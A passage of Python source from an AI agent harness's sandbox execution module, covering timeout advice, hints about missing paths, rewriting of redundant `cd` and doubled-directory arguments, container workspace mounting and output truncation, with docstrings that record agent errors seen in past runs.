    manifest is almost never at the root - every run so far has put the
    product in a subdirectory of its own. Two levels is enough for that and
    keeps this off `node_modules`.
    """
    if not repo_root:
        # `Path("")` is the current working directory, which is the harness's
        # own checkout, not a workspace. A caller with no root knows nothing
        # about the product, and guessing from the process's cwd would answer
        # a question about the wrong repository.
        return False
    try:
        root = Path(repo_root)
        if not root.is_dir():
            return False
        for manifest in (root / "package.json", *root.glob("*/package.json")):
            if manifest.is_file() and _declares_a_browser_runner(manifest):
                return True
    except Exception:  # noqa: BLE001 - never fail a refusal over a manifest
        return False
    return False


def _a_browser_runner_is_installed(repo_root: str, working_directory: str | None) -> bool:
    """Whether this workspace has Playwright to drive, as opposed to advice.

    Read from the manifests rather than from the command, so it is true for
    the `npm test` that wraps a Playwright run as well as for a direct one.
    """
    if not working_directory:
        return _any_manifest_declares_a_browser_runner(repo_root)
    try:
        import json as _json

        root = Path(repo_root)
        # `_execute_here` passes an absolute `run_in`; the tool layer passes a
        # path relative to the workspace. `Path.__truediv__` takes an absolute
        # right-hand side as the whole answer, so one line covers both.
        start = (root / working_directory) if working_directory else root
        start = start.resolve()
        for folder in (start, *start.parents):
            manifest = folder / "package.json"
            if not manifest.is_file():
                if root not in folder.parents and folder != root:
                    break
                continue
            declared = _json.loads(manifest.read_text(encoding="utf-8"))
            packages = {
                **(declared.get("dependencies") or {}),
                **(declared.get("devDependencies") or {}),
            }
            if "@playwright/test" in packages or "playwright" in packages:
                return True
            if folder == root:
                break
    except Exception:  # noqa: BLE001 - never fail a timeout message over a manifest
        return False
    return False


#: For an install that ran out of time. Servers, watchers and browser suites -
#: what the other two describe - are not what an install is.
_INSTALL_TIMEOUT_ADVICE = (
    " This was a package install. An install that runs past the limit is a slow "
    "registry or a large dependency tree, not a command that never ends: run it "
    "once more, or install fewer packages per command. Nothing was changed by "
    "the part that did not finish."
)

#: For a test run that drives no browser (LF.1641). Measured on a service run: `npm test` ran Node's own unit runner,
#: was ended at the limit five times, and each time was told about browser projects, `--project=` and a `webServer`,
#: none of which that run had. What held it: a test helper that declared a request body and never sent it, so each
#: test that posted waited out the runner's limit for one test, twenty-five of them one after another.
_TIMEOUT_ADVICE_FOR_A_TEST_RUN = (
    " This was a test run that drives no browser. A test run that does not end is one of two things. Tests that each "
    "wait on something that never comes - the reply to a request whose body was never sent, a promise nothing "
    "settles - each held to the runner's own limit for one test, one after another, until this limit. Or a server, "
    "timer or open connection that a test, or a module it imports, starts and never closes, which keeps the runner "
    "alive after its last test. Have each test close what it opens, do not start a server or open a database when a "
    "module is merely imported, and give the runner its option to exit once its tests have ended. To find the file "
    "that does not end, run one test file on its own."
)

#: A failing test's line with how long it took, as test runners print it: `✖ name (20004.7ms)`, `✕ name (5003 ms)`,
#: `× name 5003ms`. Only failing marks: a slow test that passed is not what held a run.
_A_FAILED_TEST_AND_ITS_TIME = re.compile(
    r"^\s*[✖✗✕×✘]\s+(?P<name>\S.*?)\s+\(?(?P<took>\d+(?:\.\d+)?)\s*(?P<unit>ms|s)\)?\s*$"
)
#: Seconds a failing test ran before it reads as held to a limit of its own: under the 5 seconds runners give a test.
SLOW_FAILING_TEST_SECONDS = 4.0
#: Tests and test files a timeout's note names at most.
MOST_SLOW_TESTS_NAMED = 5
#: Test files read for where a slow test is declared, at most.
_MOST_TEST_FILES_READ = 400


def _tests_that_ran_to_a_limit(output: str, repo_root: str, working_directory: str | None) -> str:
    """A note naming the failing tests the output so far shows running for seconds each, and the files that declare
    them; "" when it shows none. Never raises (LF.1641).

    A run ended at the sandbox's limit writes no report, so what it printed before is all there is to say which tests
    held it; the files are found by the tests' names, so a fixer is pointed at a file rather than at the whole suite.
    """
    try:
        slow: dict[str, float] = {}
        for line in str(output or "").splitlines():
            found = _A_FAILED_TEST_AND_ITS_TIME.match(line)
            if not found:
                continue
            took = float(found["took"]) / (1000 if found["unit"] == "ms" else 1)
            if took >= SLOW_FAILING_TEST_SECONDS:
                slow.setdefault(found["name"].strip(), took)
        if not slow:
            return ""
        root = Path(repo_root)
        project = root / (working_directory or "")
        files: list[str] = []
        read = 0
        for candidate in files_under(project, NOT_SEARCHED_FOR_A_STAGE):
            if read >= _MOST_TEST_FILES_READ or len(files) >= MOST_SLOW_TESTS_NAMED:
                break
            if not re.search(r"test|spec", candidate.name, re.I) or not candidate.is_file():
                continue
            read += 1
            try:
                text = candidate.read_text(encoding="utf-8", errors="replace")[:500_000]
            except OSError:
                continue
            if any(name in text for name in slow):
                files.append(candidate.resolve().relative_to(root.resolve()).as_posix())
        least = int(min(slow.values()))
        named = ", ".join(f"`{name}`" for name in list(slow)[:MOST_SLOW_TESTS_NAMED])
        more = f" and {len(slow) - MOST_SLOW_TESTS_NAMED} more" if len(slow) > MOST_SLOW_TESTS_NAMED else ""
        where = (" They are declared in " + ", ".join(f"`{file}`" for file in files) + ".") if files else ""
        return (f" In the output so far, {len(slow)} test(s) failed after running {least} seconds or more each, most "
                f"likely at the runner's limit for one test, each waiting on something that never came: {named}{more}."
                f"{where} Read what each of them waits on first.")
    except Exception:  # noqa: BLE001 - a note must never fail a command
        return ""


def held_to_its_time_limit(outcome: Any) -> bool:
    """Whether a sandbox answer is a command ended at its time limit, wherever it ran."""
    return isinstance(outcome, dict) and str(outcome.get("error") or "").lstrip().startswith("Command timed out")


#: How runtimes report a program or file as missing, each capturing the path.
#: `spawn /bin/sh ENOENT` is how Node reports a child whose working directory
#: does not exist - it names the program, not the directory.
_REPORTED_MISSING = (
    re.compile(r"spawn (/[\w./+-]+) ENOENT"),
    re.compile(r"No such file or directory:? '?(/[\w./+-]+)'?"),
    re.compile(r"(/[\w./+-]+): (?:No such file or directory|not found)"),
)


def _a_missing_path_that_is_here(outcome: dict) -> str:
    """A note when the output calls a path missing that exists here, or "".

    One run's `specialist_backend_2` ran its browser tests and got
    `Error: Failed to launch: Error: spawn /bin/sh ENOENT`. It concluded "this
    container lacks /bin/sh, which is required for Playwright", and deleted
    the end-to-end suite, its config and its server. `/bin/sh` was there. The
    config it had just edited gave the web server `cwd: 'simple-todo-list'`,
    resolved against a config already inside `simple-todo-list/`, and a child
    started in a directory that does not exist is reported by the name of the
    program it was starting.
    """
    text = f"{outcome.get('stdout') or ''}\n{outcome.get('stderr') or ''}\n{outcome.get('error') or ''}"
    for pattern in _REPORTED_MISSING:
        for match in pattern.finditer(text):
            path = match.group(1).rstrip(".,:;")
            try:
                present = Path(path).exists()
            except OSError:
                present = False
            if present:
                return (
                    f"'{path}' exists in this environment. An error that names it as "
                    "missing is about something else it was started with - most often "
                    "a working directory that does not exist, such as a path given "
                    "relative to the wrong folder in a command or a configuration "
                    "file. Check every directory the command and its configuration "
                    "name before concluding that a tool is unavailable here."
                )
    return ""


#: A relative path an error reports as missing, in the spellings runtimes use:
#: Node's `ENOENT: no such file or directory, open './x'` and `Cannot find
#: module 'x'`, Python's `No such file or directory: 'x'`, and the shell's
#: `x: No such file or directory`. Absolute paths are `_REPORTED_MISSING`'s.
_A_RELATIVE_PATH_MISSING = (
    re.compile(r"no such file or directory,? (?:open|stat|scandir|lstat)? ?'((?!/)[\w./@+-]+)'", re.I),
    re.compile(r"No such file or directory:? '((?!/)[\w./@+-]+)'"),
    re.compile(r"Cannot find module '((?!/)[\w./@+-]*[./][\w./@+-]+)'"),
    re.compile(r"(?m)^(?:[\w-]+: )?((?!/)[\w./@+-]+\.[\w]+): (?:No such file or directory|not found)"),
)


def _a_relative_path_missing_from_where_it_ran(
    outcome: dict, repo_root: str | Path, working_directory: str | None
) -> str:
    """A note when a relative path is missing from where the command ran, or "".

    A relative path in a command, or in a file the command reads, resolves from
    the directory the command runs in - not from the file that names it. One
    run's `specialist_ui_ux_0` wrote `todo-list/validate.mjs` reading
    `./style.css` and ran it from the workspace root, then from `todo-list`
    with the script named from the root, then flipped the path between
    `./style.css` and `todo-list/style.css` four times: ENOENT every time, a
    dozen calls, and each error named only the path, never the directory it
    was looked for in. The harness knows both, and where the file is.

    Only when exactly one workspace file ends with the reported path, so the
    note never guesses between two.
    """
    text = f"{outcome.get('stdout') or ''}\n{outcome.get('stderr') or ''}"
    if not text.strip():
        return ""
    try:
        root = Path(repo_root).resolve()
        ran_in = (root / (working_directory or "")).resolve()
    except OSError:
        return ""
    for pattern in _A_RELATIVE_PATH_MISSING:
        for match in pattern.finditer(text):
            wanted = match.group(1).rstrip(".,:;")
            while wanted.startswith("./"):
                wanted = wanted[2:]
            if not wanted or wanted.startswith("../") or (ran_in / wanted).exists():
                continue
            name = wanted.rsplit("/", 1)[-1]
            try:
                found = [
                    candidate.relative_to(root).as_posix()
                    for candidate in files_under(root, NOT_SEARCHED_FOR_A_STAGE, name)
                    if candidate.is_file()
                    and candidate.relative_to(root).as_posix().endswith(wanted)
                ]
            except Exception:  # noqa: BLE001 - a note must never fail a command
                return ""
            if len(found) != 1:
                continue
            here = found[0]
            base = here[: -len(wanted)].rstrip("/")
            where = f"'{working_directory}'" if working_directory else "the workspace root"
            instead = f"working_directory '{base}'" if base else "no working_directory"
            return (
                f"'{match.group(1)}' was looked for in the directory this command ran "
                f"in, {where}, and is not there. It is at '{here}'. A relative path - "
                "in the command or in a file the command reads - resolves from the "
                "working directory, not from the file that names it. Run with "
                f"{instead} and name every other path relative to that, or change the "
                "path to be relative to where it runs."
            )
    return ""


def _timeout_advice(
    repo_root: str, working_directory: str | None, command: Sequence[str] = (), output: str = ""
) -> str:
    """Which of the advice above this command and workspace have earned.

    The browser advice is about a test run - "the whole suite run at once ...
    or a `webServer` that never came up" - so it goes only to a command that
    runs tests. One run's testing specialist started its own `node server.js`,
    which never exits, and was told "the likely causes are different" from the
    server its command was. And only to a test run that drives a browser: a
    project with a browser runner installed also has unit tests, and its `npm
    test` running Node's own runner was told about browser projects five times
    (LF.1641); that run gets the advice for a test run, with the failing tests
    `output` (what it printed before the limit) shows running for seconds each.
    """
    if command and _fetches_dependencies(command):
        return _INSTALL_TIMEOUT_ADVICE
    if command and _runs_tests(command) and _drives_a_browser(repo_root, working_directory, command) is False:
        return _TIMEOUT_ADVICE_FOR_A_TEST_RUN + _tests_that_ran_to_a_limit(output, repo_root, working_directory)
    if (not command or _runs_tests(command)) and _a_browser_runner_is_installed(
        repo_root, working_directory
    ):
        return _TIMEOUT_ADVICE_WITH_A_BROWSER
    return _TIMEOUT_ADVICE


def _drives_a_browser(repo_root: str, working_directory: str | None, command: Sequence[str]) -> bool | None:
    """Whether this test command runs a browser runner of `app.stacks.test_runners`, read through a manifest script;
    None when it names a script that cannot be read. Never raises."""
    try:
        from app.stacks import test_runners

        return test_runners.runs_in_a_browser(command, Path(repo_root) / (working_directory or ""))
    except Exception:  # noqa: BLE001 - unknown, so the advice stays as it was
        return None


def strip_a_redundant_cd(
    command: Sequence[str], working_directory: str | None
) -> tuple[list[str], str | None]:
    """Drop a leading `cd <dir> &&` that names the directory already in force.

    Measured live on 2026-09-21, twice in one run, by two different roles::

        specialist_ui_ux_2   ["cd", "task-manager", "&&", "node", "--check", "app.js"]
                             working_directory: "task-manager"
        defect_fix_1_0       ["cd", "task-manager", "&&", "npx", "playwright", ...]
                             working_directory: "task-manager"

    Both were refused with "`cd` is not a program. Pass `working_directory`" -
    and both had *already passed it*, naming the very directory the `cd` asks
    for. The refusal is correct about `cd` and useless about the situation: the
    agent did the right thing and added a belt to its braces, and paid a model
    call for it.

    This is the `strip_a_doubled_working_directory` shape - an agent expressing
    the same intent twice - and it takes the same answer: recognise it, do what
    was meant, and say so.

    Narrow on purpose. The prefix is dropped only when the `cd` target resolves
    to the same place as `working_directory`. A `cd` somewhere *else* is a real
    disagreement about where the command should run, and guessing which half is
    right would be the clever-rather-than-safe move this module avoids: it stays
    refused, with the message that already explains what to pass.
    """
    # A string, not a list, is refused downstream with a message that says so.
    # `list()` on it would split it into characters and the refusal would name a
    # one-letter executable instead. `strip_a_doubled_working_directory` carries
    # the same guard for the same reason, and leaving it out here reintroduced
    # the defect its comment describes - caught by
    # `test_a_command_string_is_still_refused`.
    if isinstance(command, (str, bytes)):
        return command, None  # type: ignore[return-value]
    argv = list(command)
    if len(argv) < 4 or str(argv[0]) != "cd" or str(argv[2]) != "&&":
        return argv, None
    if not working_directory:
        return argv, None

    target = str(argv[1]).strip().strip("/")
    here = str(working_directory).strip().strip("/")
    if target != here and target not in {".", "./"}:
        return argv, None

    rest = [str(part) for part in argv[3:]]
    if not rest:
        return argv, None
    return rest, (
        f"Dropped the leading `cd {argv[1]} &&`: working_directory is already "
        f"'{working_directory}', so the command runs there anyway. There is no "
        "shell here, so `cd` would have been refused - passing "
        "`working_directory`, as you did, is the whole answer."
    )


def strip_a_doubled_working_directory(
    command: Sequence[str], repo_root: str, working_directory: str | None
) -> tuple[list[str], str | None]:
    """Drop a project directory an argument repeats from `working_directory`.

    An agent that sets `working_directory` to the project and then writes the
    project into the path as well produces `todo-app/todo-app/app.test.mjs`,
    which exists nowhere. Seen in at least seven runs:

        One run  simple-to-do-list-app/simple-to-do-list-app/app.test.js
        one run  simple-to-do-list-app/simple-to-do-list-app/tests.test.js  (x6)
        one run  simple-to-do-list-app/simple-to-do-list-app/app.test.mjs
        one run  task-manager/task-manager/*.test.*
        one run  simple-to-do-list-app/simple-to-do-list-app/app.test.mjs

    The ambiguity is real - nothing says whether a path argument resolves
    against the workspace root or against `working_directory` - so the agent
    guesses, and half the time it guesses the same prefix twice.

    Rewritten only when the path as given does NOT exist and the stripped one
    DOES. That is what makes this safe rather than clever: a project that
    genuinely contains a directory of its own name still resolves as written,
    because then the original exists and nothing is touched.

    That test cannot decide a command that *creates* the path, because then
    neither version exists yet - and such a command succeeds, so no failure and
    no hint ever follows it. Measured live on one run:

        06:29:00  test_round_0  wd='task-manager'  mkdir -p task-manager/e2e

    which made `task-manager/task-manager/e2e`, an empty directory that is still
    in the shipped workspace. The stage then wrote
    `task-manager/e2e/todo.spec.ts` - `write_artifact` paths are workspace-
    relative - so the file landed in the right place and the run carried a stray
    directory, and two later `ls /task-manager/e2e` calls were answered with a
    hint pointing at the doubled path.

    So for a command whose whole purpose is to create a directory, the prefix is
    stripped even when the stripped path does not exist yet. That is safe
    because it only applies when neither path exists - nothing is being shadowed
    - and creating `X/X/...` from inside `X` is not a thing anyone intends. The
    agent's own model is workspace-relative throughout, which is what stripping
    produces.

    Across the 27 current-generation runs, 42 commands name a path that repeats
    their working directory. Most fail, and the failure hint already names where
    the file really is; these are the ones that silently succeed.
    """
    # A string, not a list, is refused downstream with a message that says so.
    # `list()` on it would split it into characters and the refusal would name
    # a one-letter executable instead - which is exactly what it did.
    if isinstance(command, (str, bytes)) or not working_directory:
        return command if isinstance(command, (str, bytes)) else list(command), None
    prefix = str(working_directory).strip("/")
    if not prefix:
        return list(command), None
    try:
        base = Path(repo_root).resolve() / prefix
    except Exception:  # noqa: BLE001 - a guard must not fail the command
        return list(command), None

    # A command that makes a directory rather than reading one. `install` is
    # here for `install -d`, which is the same intent spelled differently.
    creates_the_path = os.path.basename(str(command[0])) in {"mkdir", "install"} if command else False

    rewritten: list[str] = []
    changed: list[str] = []
    created: list[str] = []
    for part in command:
        argument = str(part)
        # `./project/app.test.mjs` and `/project/app.test.mjs` mean the same
        # thing to the model as `project/app.test.mjs`, and it writes all
        # three. Comparing the raw string missed the first two: one run
        # sent `["node", "--test", "./simple-to-do-list-app/app.test.mjs"]`
        # with `working_directory` already set to the project, and the guard
        # written for exactly that shape did not fire over one `.`.
        bare = argument.lstrip("/")
        while bare.startswith("./"):
            bare = bare[2:]
        if bare.startswith(f"{prefix}/"):
            shortened = bare[len(prefix) + 1 :]
            try:
                # `lexists`: a virtualenv's `bin/python` is a link to the sandbox image's interpreter, which the
                # worker does not have, so `exists()` called it missing and `tasks-api/.venv/bin/python` run in
                # `tasks-api` was left doubled - exit 127 in the container, 7 calls in 3 runs (TR.9, LF.1522).
                if not os.path.lexists(base / bare) and os.path.lexists(base / shortened):
                    rewritten.append(shortened)
                    changed.append(f"{argument} -> {shortened}")
                    continue
                # Neither exists, and this command is about to make one of
                # them. Declined when a directory of the same name really is
                # nested here - then the layout is genuine and the agent may
                # mean it, which is the case the original rule protects.
                if (
                    creates_the_path
                    and shortened
                    and not (base / bare).exists()
                    and not (base / prefix).is_dir()
                ):
                    rewritten.append(shortened)
                    created.append(f"{argument} -> {shortened}")
                    continue
            except OSError:
                pass
        rewritten.append(argument)
    if not changed and not created:
        return list(command), None
    reasons = []
    if changed:
        reasons.append(
            ", ".join(changed)
            + " (the path as given does not exist; the shortened one does)"
        )
    if created:
        reasons.append(
            ", ".join(created)
            + " (this command creates the path, and creating it under the "
            "directory of the same name would have made "
            f"'{prefix}/{prefix}/...', which nothing else would then find)"
        )
    return rewritten, (
        "Note: the working directory is already '"
        + prefix
        + "', so "
        + "; ".join(reasons)
        + ". Paths in a command are relative to the working directory."
    )


def _workspace_mount(workspace: str) -> list[str]:
    """How the sandbox container sees the workspace: a sub-path of the data volume, or the path on the host (LR.30).

    Found in the launch review: the workspace lives in the worker's named data volume (`/app/data/...`), a path the
    host's Docker does not have, so container mode could not mount it and the deployment ran every command in the
    worker itself. With `SANDBOX_WORKSPACE_VOLUME` (the volume's name) the container mounts the workspace's sub-path
    of that volume - only that run's workspace, nothing else of the harness's data.
    """
    volume = os.environ.get("SANDBOX_WORKSPACE_VOLUME", "").strip()
    root = os.environ.get("SANDBOX_VOLUME_ROOT", os.environ.get("DATA_DIR", "/app/data")).rstrip("/")
    if volume and (workspace == root or workspace.startswith(root + "/")):
        subpath = os.path.relpath(workspace, root)
        return ["--mount", f"type=volume,src={volume},dst=/workspace,volume-subpath={subpath}"]
    return ["-v", f"{workspace}:/workspace"]


#: Where a command's container sees the run's workspace (`_workspace_mount`).
CONTAINER_WORKSPACE = "/workspace"

#: The worker's settings a command's container is given as they are: none is a path. The worker's proxies are
#: not among them - they name hosts on the worker's networks, which a command's container is not on.
_CONTAINER_PASSTHROUGH = ("LANG", "LC_ALL", "TZ")


def _container_path(path: str, workspace: str) -> str | None:
    """A worker path as a command's container sees it: under its workspace mount, or None for one outside the workspace."""
    workspace = os.path.abspath(workspace)
    absolute = os.path.abspath(path)
    if absolute == workspace:
        return CONTAINER_WORKSPACE
    if absolute.startswith(workspace + os.sep):
        return CONTAINER_WORKSPACE + "/" + os.path.relpath(absolute, workspace).replace(os.sep, "/")
    return None


def _as_the_container_sees_it(value: str, workspace: str, stand_ins: list[str]) -> str | None:
    """An environment value moved into a command's container, or None when nothing of it is there to see.

    A value that is not a path, or a path the worker does not have (one meant for the container's own filesystem),
    is kept as it is. A path in the workspace moves under its mount. A path only the worker has is dropped - unless it
    is an empty directory, a fresh place the caller made for the command (a home, a data directory): that gets an
    empty directory of its own under the workspace's harness home, noted in `stand_ins` so it is removed afterwards.
    A list of paths keeps the entries the container can see.
    """
    parts = value.split(os.pathsep)
    if not value or not all(part.startswith("/") for part in parts):
        return value
    kept = []
    for part in parts:
        moved = _container_path(part, workspace)
        if moved is None and not os.path.exists(part):
            moved = part
        elif moved is None and os.path.isdir(part) and not os.listdir(part):
            stand_in = os.path.join(workspace, ".agent-home", "tmp", f"stand-in-{uuid.uuid4().hex[:12]}")
            os.makedirs(stand_in, exist_ok=True)
            stand_ins.append(stand_in)
            moved = _container_path(stand_in, workspace)
        if moved:
            kept.append(moved)
    return os.pathsep.join(kept) or None


def _container_environment(
    workspace: str, extra_env: Dict[str, str] | None, stand_ins: list[str], memory: int | None = None,
) -> tuple[Dict[str, str], list[str]]:
    """What `_child_environment` gives a command run here, as a command's own container sees it; and its PATH's front.

    A command's container got `HOME=/tmp` and nothing else, and its /tmp is a small tmpfs that may not hold anything
    executed: `go test` builds its test binaries in TMPDIR, cargo, NuGet, Maven and npm keep their caches under HOME,
    and a suite that starts the product reads ACCEPTANCE_PORT. So HOME is the workspace's harness home and TMPDIR a
    directory in it - both on the mounted workspace, so a cache outlives the command as it does in-container - with
    the toolchain settings, the concurrency budget, a port, and the caller's values moved into the container
    (`_as_the_container_sees_it`). PATH is the image's own: it alone knows where its toolchain is. What goes in front
    of it - the project's virtualenv, or a caller's PATH entries in the workspace - is returned to be put there when
    the command starts (`_with_the_path_in_front`). The browsers are the image's (its PLAYWRIGHT_BROWSERS_PATH), and
    otherwise land in HOME's cache, where the browser runner's own default looks.
    """
    temporary = os.path.join(workspace, ".agent-home", "tmp")
    os.makedirs(temporary, exist_ok=True)
    environment = {key: os.environ[key] for key in _CONTAINER_PASSTHROUGH if os.environ.get(key)}
    environment["HOME"] = _container_path(os.path.join(workspace, ".agent-home"), workspace) or CONTAINER_WORKSPACE
    environment["TMPDIR"] = _container_path(temporary, workspace) or CONTAINER_WORKSPACE
    # A JVM reads its own temporary directory, not TMPDIR, and so wrote to the container's /tmp, which is mounted
    # `noexec`: a native library a Java dependency unpacks there could not be loaded. Measured on a Java run: SQLite's
    # driver failed `NativeDB._open_utf8` at start, and the product never started.
    environment["JAVA_TOOL_OPTIONS"] = f"-Djava.io.tmpdir={environment['TMPDIR']}"
    environment.update(TOOLCHAIN_ENVIRONMENT)
    environment.update(_concurrency_environment(memory))
    environment["ACCEPTANCE_PORT"] = str(_a_free_port())
    virtualenv = _the_project_virtualenv(workspace, follow_links=False)
    in_front = [_container_path(virtualenv, workspace) or ""] if virtualenv else []
    for key, value in (extra_env or {}).items():
        if key == "PATH":
            # The caller's PATH replaces the whole of it in-container, the virtualenv included; here only its
            # entries in the workspace can be put in front of the image's own.
            in_front = [entry for entry in (_container_path(part, workspace) for part in str(value).split(os.pathsep)
                                             if part.startswith("/")) if entry]
            continue
        moved = _as_the_container_sees_it(str(value), workspace, stand_ins)
        if moved is None:
            logger.info("Not giving %s to a command's container: only the worker has %s", key, value)
            continue
        environment[key] = moved
    return environment, [entry for entry in in_front if entry]


def _with_the_path_in_front(argv: list[str], in_front: list[str]) -> list[str]:
    """`argv`, started with `in_front` ahead of the image's own PATH - which only the container knows."""
    if not in_front:
        return argv
    return ["/bin/sh", "-c", 'PATH="$1:$PATH"; export PATH; shift; exec "$@"', "sh", ":".join(in_front), *argv]


def _a_pin_the_image_does_not_carry(workspace: str) -> str:
    """What to say when this workspace pinned a runtime and its pack's image runs its commands; "" otherwise.

    In-container, a pinned runtime is put first on every command's PATH from the cache the worker keeps
    (`app.tools.runtimes`). That cache is the worker's own, and a pack's image is the one image holding the pack's
    toolchain, its runners and the browsers together, so the pin is not honoured there - and said so, rather than
    left for a version mismatch to say it later. Without a pack's image the pin chooses the image (`_image_for`).
    """
    try:
        from app.stacks.contract import the_pack
        from app.tools.runtimes import recorded

        pins = recorded(workspace)
        found = the_pack(workspace)
    except Exception:  # noqa: BLE001 - nothing known to say
        return ""
    if not pins or found is None or not found[0].sandbox_image:
        return ""
    named = ", ".join(f"{name} {entry.get('version', '')}".strip() for name, entry in sorted(pins.items()))
    return (
        f"This workspace asked for {named} with use_runtime, but each command here runs in a container from the "
        f"pack's own image (`{found[0].sandbox_image}`), which carries the pack's toolchain; the runtime asked for is "
        "not in it and was not used. Work with the version the image has."
    )


def _docker_binary() -> str:
    binary = shutil.which("docker") or shutil.which("podman")
    if not binary:
        raise SandboxUnavailable(
            "No container runtime found on PATH, so a command cannot be given its own "
            "container. Either make Docker or Podman reachable from this process, or set "
            "SANDBOX_EXECUTION_MODE=in-container to run commands in this container instead "
            "(weaker isolation of the command, but no access to the host), or set "
            "ALLOW_COMMAND_EXECUTION=false to disable execution tools explicitly."
        )
    return binary


def execution_enabled() -> bool:
    """Execution is opt-in. The previous default was 'true' - fail-open."""
    return os.environ.get("ALLOW_COMMAND_EXECUTION", "false").strip().lower() in {"1", "true", "yes", "on"}


def execution_readiness() -> tuple[bool, str]:
    """Whether a command can run from this process, and in a sentence why or why not.

    A run that cannot run commands can still write a product, but never
    install, build or test it, so every check that needs a command fails and
    the run spends its model calls on a result nobody can verify. That is
    worth knowing before the first call, not after the last.
    """
    if not execution_enabled():
        return False, (
            "Command execution is turned off (ALLOW_COMMAND_EXECUTION is not true), so a "
            "run could write a product but never install, build or test it. Set "
            "ALLOW_COMMAND_EXECUTION=true for the worker, with SANDBOX_EXECUTION_MODE "
            "chosen for the isolation this deployment needs."
        )
    if execution_mode() == IN_CONTAINER_MODE:
        return True, "Commands run in the worker's own container."
    try:
        binary = _docker_binary()
    except SandboxUnavailable as error:
        return False, str(error)
    try:
        probe = subprocess.run(
            [binary, "version", "--format", "{{.Server.Version}}"],
            capture_output=True, text=True, errors="replace", timeout=15, check=False,
        )
    except (OSError, subprocess.SubprocessError) as error:
        return False, f"The container runtime '{binary}' could not be asked for its version: {error}"
    if probe.returncode != 0:
        reason = (probe.stderr or probe.stdout or "").strip().splitlines()
        return False, (
            f"Commands are to run in their own containers, but '{binary}' cannot reach its "
            f"daemon ({reason[0] if reason else f'exit {probe.returncode}'}). Mount a working "
            "runtime socket into the worker, or set SANDBOX_EXECUTION_MODE=in-container."
        )
    return True, "Commands run in their own containers."


def _as_workspace_relative(text: str, workspace: str) -> str:
    """Rewrite the host's workspace path out of command output.

    A command runs with the workspace mounted at its real path, so anything it
    prints - a traceback, a "file not found", a compiler error - quotes that
    path. The agent reads it and uses it, and every filesystem tool it holds
    then fails, because inside the agent the workspace is rooted at "/".

    Measured on one run: agents called `ls` against that exact string four
    times in a row across two stages, every attempt returning `path_not_found`,
    and passed it to `node` and `read_file` besides. Removing it from the
    prompts is only half the fix - command output puts it back.

    Rewritten to a *relative* path, not a rooted one. Command output is most
    often read back into another command, and commands already run with the
    workspace as their working directory - so `simple-todo-list-app/app.js`
    works there while `/simple-todo-list-app/app.js` does not. That second form
    is not hypothetical either: agents built shell commands from rooted paths
    three times in one stage on one run, and every one failed. The artifact
    tools accept a relative path too, so this form is the one that works
    everywhere the agent might paste it.
    """
    if not workspace or not text:
        return text
    root = str(workspace).rstrip("/")
    if not root:
        return text
    # The trailing-slash form first, so `<root>/docs` becomes `docs` rather than
    # a stray leading separator; the bare root becomes `.`, the workspace itself.
    return text.replace(f"{root}/", "").replace(root, ".")


def _truncate(text: str, label: str = "output", workspace: str | None = None) -> str:
    """Cap output for the model, keeping the whole of it on disk.

    The tail is kept as well as the head: a build's actual error is almost
    always in the last lines, and a head-only cut reliably discards it.

    `workspace` tags the entry with the run it came from. The journal is one
    shared directory, so without the tag `read_command_output` could neither list
    a run's own entries nor keep from offering another run's.

    Before the cut, the runs of stack frames outside the project are collapsed
    (`app.analysis.tracebacks`, plan SZ.3), so the cut falls on what remains;
    the journal keeps the output whole.
    """
    if len(text) <= MAX_OUTPUT_SIZE:
        return text

    from app.analysis.tracebacks import without_outside_frames
    from app.tools.journal import scope_of, write_entry

    reference = write_entry(label, text, scope=scope_of(workspace))
    shown = without_outside_frames(text, workspace)
    if len(shown) <= MAX_OUTPUT_SIZE:
        return shown + (f"\n\n...[full output saved as {reference}]...\n" if reference else "")
    head = shown[: int(MAX_OUTPUT_SIZE * 0.4)]
    tail = shown[-int(MAX_OUTPUT_SIZE * 0.4):]
    pointer = (
        f"\n\n...[{len(text) - len(head) - len(tail)} bytes omitted"
        + (f"; full output saved as {reference}" if reference else "")
        + "]...\n\n"
    )
    return head + pointer + tail


def _ledger_path(repo_root: str) -> Path | None:
    """Where this run's execution ledger lives, or None if it cannot be placed.

    Keyed by the workspace directory name, which is per-run
    (`<product>-run-<uuid>`), so no run id has to be plumbed through the tool
    layer to reach here.

    Under DATA_DIR rather than in the workspace: the workspace is product
    output, listed as run artifacts and archived, and an execution log is
    neither.
    """
    try:
        name = Path(repo_root).resolve().name
        if not name:
            return None
        directory = Path(os.environ.get("DATA_DIR", ".")) / "ledger"
        directory.mkdir(parents=True, exist_ok=True)
        return directory / f"{re.sub(r'[^A-Za-z0-9_.-]+', '-', name)}.jsonl"
    except Exception:  # noqa: BLE001 - a missing ledger is not a failed command
        return None


def _as_exit_code(value: Any) -> int | None:
    """Normalise a returncode to an int.

    The executor renders it as a *string* on every path, which is fine for the
    model but makes `== 0` quietly false for anything comparing programmatically.
    """
    if value is None:
        return None
    try:
        return int(value)
    except (TypeError, ValueError):
        return None


def _same_invocation(
    entry: dict, argv: list[str], working_directory: str | None
) -> bool:
    """Whether a ledger entry is this same command, run in the same place.

    Entries written before the working directory was recorded have no such
    key; they match on argv alone, so an upgrade mid-run degrades to the old
    behaviour rather than silently reporting "never run before".
    """
    if entry.get("command") != argv:
        return False
    recorded = entry.get("working_directory")
    if recorded is None:
        return True
    return recorded == _where_it_ran(working_directory)


def _where_it_ran(working_directory: str | None) -> str:
    """One spelling for the directory a command ran in.

    The model writes `/proj` and `proj` for the same place, and an unset
    working directory means the workspace root. Normalising here is what lets
    two entries be compared at all.
    """
    text = (working_directory or "").strip().strip("/")
    return text or "."


#: TAP's own summary lines, as `node --test` and anything TAP-compatible
#: print them. Not anchored: the output reaches here inside a JSON string.
# Node's TAP reporter writes "# pass 12"; its spec reporter, which the stack
# packs' unit scripts use, writes "ℹ pass 12". Reading only the first left
# every unit run of every pack-built project without counts - one run's Sprint
# Records said "Passed: 0, Failed: 0" for a suite of twelve passing tests.
_TAP_PASS = re.compile(r"^\s*[#ℹ]\s*pass\s+(\d+)", re.M)
_TAP_FAIL = re.compile(r"^\s*[#ℹ]\s*fail\s+(\d+)", re.M)
_TAP_TESTS = re.compile(r"^\s*[#ℹ]\s*tests\s+(\d+)", re.M)

#: How each test runner reports its totals.
#:
#: The counts were read from TAP alone - `# pass N`, `# fail N`, `# tests N` -
#: which is what `node --test` emits and nothing else does. Every other runner
#: reported its results in its own words and the ledger recorded no counts, so
#: `_fewer_pass_than_last_time` had nothing to compare and could not fire.
#:
#: Measured across all 50 transcripts: 40 of the 41 runs that ran a suite
#: reached a green one at some point, **39 of those 40 went green and then red
